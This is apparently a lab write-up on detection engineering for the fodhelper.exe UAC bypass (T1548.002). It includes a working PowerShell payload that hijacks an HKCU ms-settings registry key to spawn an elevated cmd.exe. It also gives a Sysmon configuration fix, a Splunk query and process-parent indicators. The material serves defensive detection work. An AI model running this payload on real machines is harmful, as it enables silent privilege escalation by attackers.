# Lab Entry: UAC Bypass via Fodhelper Registry Hijack (T1548.002)

**MITRE Tactic:** Privilege Escalation (TA0004)
**MITRE Technique:** T1548.002
**Sigma Rules:**
- [uac_bypass_fodhelper.yml](../rules/windows/privilege_escalation/uac_bypass_fodhelper.yml)
- [uac_bypass_fodhelper_execution.yml](../rules/windows/privilege_escalation/uac_bypass_fodhelper_execution.yml)

**Date:** 2026-03
**Status:** Lab Validated ✅

---

## Executive Summary

- **Tactic:** Privilege Escalation (TA0004)
- **Technique:** Bypass User Account Control: `fodhelper.exe` (T1548.002)
- **Hypothesis:** Threat actors will attempt to elevate privileges silently from Medium to High Integrity by hijacking the registry path of auto-elevating native Windows binaries (Features on Demand Helper - LotL).
- **Engineering Finding:** Identified a critical visibility gap in default Sysmon configurations (e.g., SwiftOnSecurity). The `HKCU\Software\Classes` hive is typically excluded due to noise, rendering registry-based UAC bypasses invisible.

---

## Attack Emulation

- **Objective:** Manipulate the registry to intercept the execution flow of the auto-elevating `fodhelper.exe` binary, forcing it to spawn a high-integrity `cmd.exe` shell.
- **Execution Method:** Native PowerShell utilized to build the deceptive registry structure without touching disk with an executable.

**Attack Payload:**

PowerShell

```powershell
New-Item -Path "HKCU:\Software\Classes\ms-settings\Shell\Open\command" -Force
New-ItemProperty -Path "HKCU:\Software\Classes\ms-settings\Shell\Open\command" -Name "DelegateExecute" -Value "" -Force
Set-ItemProperty -Path "HKCU:\Software\Classes\ms-settings\Shell\Open\command" -Name "(default)" -Value "cmd.exe" -Force
Start-Process "C:\Windows\System32\fodhelper.exe"
```

![Attack payload execution and privilege validation](assets/fodhelper_powershell_execution.png)

*Validation: Execution resulted in a secondary `cmd.exe` window with `SeDebugPrivilege` and `SeImpersonatePrivilege` enabled, confirming successful silent escalation.*

---

## Detection Engineering & Telemetry Analysis

To detect this activity, the Sysmon configuration was patched with a targeted inclusion rule for `\Classes\ms-settings\`.

![Sysmon config patch for Classes ms-settings inclusion](assets/fodhelper_sysmonconfig.png)

**SPL Query:**

index=* sourcetype="sysmon" (EventCode=13 OR EventCode=1) ("ms-settings" OR "fodhelper.exe*")
| table _time, EventCode, Image, TargetObject, Details, CommandLine, ParentImage

![Splunk detection results showing staging and detonation events](assets/fodhelper_splunk_detection.png)

**Telemetry Breakdown:**

1. **The Staging (Event ID 13 - Registry Value Set):**
   - Sysmon explicitly captures `powershell.exe` modifying the `HKCU` hive.
   - `TargetObject` points to `...\ms-settings\Shell\Open\command\(Default)`.
   - `Details` reveals the injected payload: `cmd.exe`.

2. **The Detonation (Event ID 1 - Process Creation):**
   - **Indicator of Compromise (IoC):** `fodhelper.exe` acts as the `ParentImage` to `cmd.exe`.
   - *Analyst Note:* `fodhelper.exe` is a background OS utility and should rarely, if ever, spawn a command interpreter. This Parent/Child relationship is a high-confidence, low-false-positive indicator of a UAC bypass attempt.

---

## Windows Event Logs:

![Windows Event Logs showing Event 13 Registry Value Set chain](assets/fodhelper_event_viewer_1.png)

![Windows Event Logs showing Event 13 Shell Open command Default](assets/fodhelper_event_viewer_2.png)

![Windows Event Logs showing Event 1 Process Create fodhelper](assets/fodhelper_event_viewer_3.png)

![Windows Event Logs showing Event 1 Process Create cmd.exe](assets/fodhelper_event_viewer_4.png)

![Windows Event Logs showing Event 1 Process Create cmd.exe](assets/fodhelper_event_viewer_5.png)